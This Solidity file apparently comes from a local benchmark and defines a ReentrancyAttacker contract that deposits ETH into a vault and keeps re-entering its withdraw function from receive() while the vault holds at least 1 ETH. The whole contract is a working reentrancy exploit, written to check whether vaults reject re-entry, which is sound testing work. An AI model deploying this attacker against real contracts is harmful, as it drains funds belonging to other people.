
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface IVault {
    function deposit() external payable;
    function withdraw() external;
}

/// @title ReentrancyAttacker
/// @notice Controlled attacker contract for the local benchmark.
contract ReentrancyAttacker {
    IVault public immutable vault;

    uint256 public reentryCount;

    constructor(address vaultAddress) {
        require(vaultAddress != address(0), "Invalid vault");
        vault = IVault(vaultAddress);
    }

    function attack() external payable {
        require(msg.value > 0, "Send ETH to attack");

        vault.deposit{value: msg.value}();
        vault.withdraw();
    }

    receive() external payable {
        reentryCount++;

        // Continue re-entering while the vault has at least 1 ETH.
        if (address(vault).balance >= 1 ether) {
            try vault.withdraw() {
                // Re-entry succeeded.
            } catch {
                // A protected vault should reject the re-entry.
            }
        }
    }
}
